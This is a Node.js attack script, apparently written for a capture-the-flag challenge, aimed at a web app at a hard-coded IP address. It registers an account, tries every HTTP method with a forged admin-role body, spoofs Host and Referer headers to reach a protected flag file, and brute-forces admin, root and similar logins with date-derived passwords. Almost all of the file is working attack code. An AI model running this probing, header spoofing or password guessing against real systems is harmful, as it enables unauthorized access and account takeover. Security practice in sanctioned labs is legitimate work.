import http from 'node:http';

const HOST = '110.42.47.164';
const P = 32073;

function call(port, path, { method = 'GET', body = null, cookie = null, headers = {} } = {}) {
  return new Promise((resolve) => {
    const h = { ...headers };
    if (body) { h['Content-Type'] = 'application/json'; h['Content-Length'] = Buffer.byteLength(body); }
    if (cookie) h['Cookie'] = cookie;
    const r = http.request({ host: HOST, port, path, method, headers: h, timeout: 6000 }, (res) => {
      let d = '';
      res.setEncoding('utf8');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, headers: res.headers }));
    });
    r.on('timeout', () => { r.destroy(); resolve({ status: 'to', text: '' }); });
    r.on('error', (e) => resolve({ status: 'err' + e.code, text: '' }));
    if (body) r.write(body);
    r.end();
  });
}

const un = 'mth' + Date.now().toString(36).slice(-6);
const reg = await call(P, '/api/register', { method: 'POST', body: JSON.stringify({ username: un, password: 'Passw0rd!' }) });
const sid = /sid=([0-9a-f]{32})/.exec(reg.headers['set-cookie'] || '')?.[1];
console.log('session:', un, sid);

console.log('\n=== 1. method matrix on api routes (with valid sid) ===');
const routes = ['/api/me', '/api/posts', '/api/login', '/api/register', '/api/logout'];
for (const r of routes) {
  const line = [];
  for (const m of ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS', 'HEAD']) {
    const res = await call(P, r + (r === '/api/posts' ? '?page_id=MQ==' : ''), { method: m, cookie: 'sid=' + sid, body: m === 'POST' || m === 'PUT' || m === 'PATCH' ? '{"role":"admin"}' : null });
    line.push(`${m}:${res.status}`);
  }
  console.log('  ' + r.padEnd(16), line.join(' '));
}

console.log('\n=== 2. Host header variants (root + flag path) ===');
const hosts = ['blog-assets-1250000000.cos.ap-guangzhou.myqcloud.com', 'cos.ap-guangzhou.myqcloud.com',
  'admin.internal', 'internal', 'localhost', '127.0.0.1', 'blog.local', 'app', 'web'];
for (const h of hosts) {
  const a = await call(P, '/flag-part2.txt', { headers: { Host: h } });
  const b = await call(P, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { Host: h } });
  console.log('  Host:' + h.padEnd(56), 'root=' + a.status + '/' + a.text.length, '/cos=' + b.status + '/' + b.text.length);
}

console.log('\n=== 3. Referer / Origin variants on /cos ===');
const refs = ['http://110.42.47.164:32073/admin', 'http://110.42.47.164:32073/admin/', '/admin',
  'http://localhost/admin', 'http://127.0.0.1/', 'https://isctf2026.bluesharkinfo.com/admin'];
for (const r of refs) {
  const res = await call(P, '/cos/blog-assets-1250000000/flag-part2.txt', { cookie: 'sid=' + sid, headers: { Referer: r } });
  console.log('  Referer:' + r.padEnd(48), res.status, res.text.length);
}

console.log('\n=== 4. date-derived passwords for admin ===');
const pw = [];
for (const y of ['2026', '2025', '2024']) {
  for (const sfx of ['0101', '01', '-01-01', '0101000000', '0101 0000', '_0101', '@0101', '0101!', '01_01', '/01/01']) {
    pw.push(y + sfx);
  }
}
pw.push('2026-01-01 00:00', '202601010000', '0000', '20260101', '2026.01.01');
let hit = 0;
for (const p of pw) {
  for (const u of ['admin', 'administrator', 'root', 'coinsheep']) {
    const res = await call(P, '/api/login', { method: 'POST', body: JSON.stringify({ username: u, password: p }) });
    if (res.status !== 401) { console.log('  HIT', u, p, res.status, res.text.slice(0, 80)); hit++; }
  }
}
console.log('  date-pw tried', pw.length * 4, 'hits', hit);
